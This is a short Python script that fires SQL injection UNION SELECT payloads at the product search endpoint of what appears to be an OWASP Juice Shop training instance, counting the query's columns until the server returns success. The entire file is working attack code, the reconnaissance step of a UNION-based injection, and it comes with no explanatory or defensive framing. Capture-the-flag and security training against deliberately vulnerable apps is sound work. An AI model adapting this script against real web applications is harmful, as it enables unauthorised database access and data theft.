import requests
import sys

url = "http://juice-shop:3000/rest/products/search"

def check_columns(num):
    payload = "')) UNION SELECT " + ",".join([str(i) for i in range(1, num + 1)]) + "--"
    params = {'q': payload}
    try:
        r = requests.get(url, params=params)
        if r.status_code == 200:
            print(f"Found number of columns: {num}")
            return True
    except Exception as e:
        print(e)
    return False

for i in range(1, 20):
    print(f"Testing {i} columns...")
    if check_columns(i):
        break
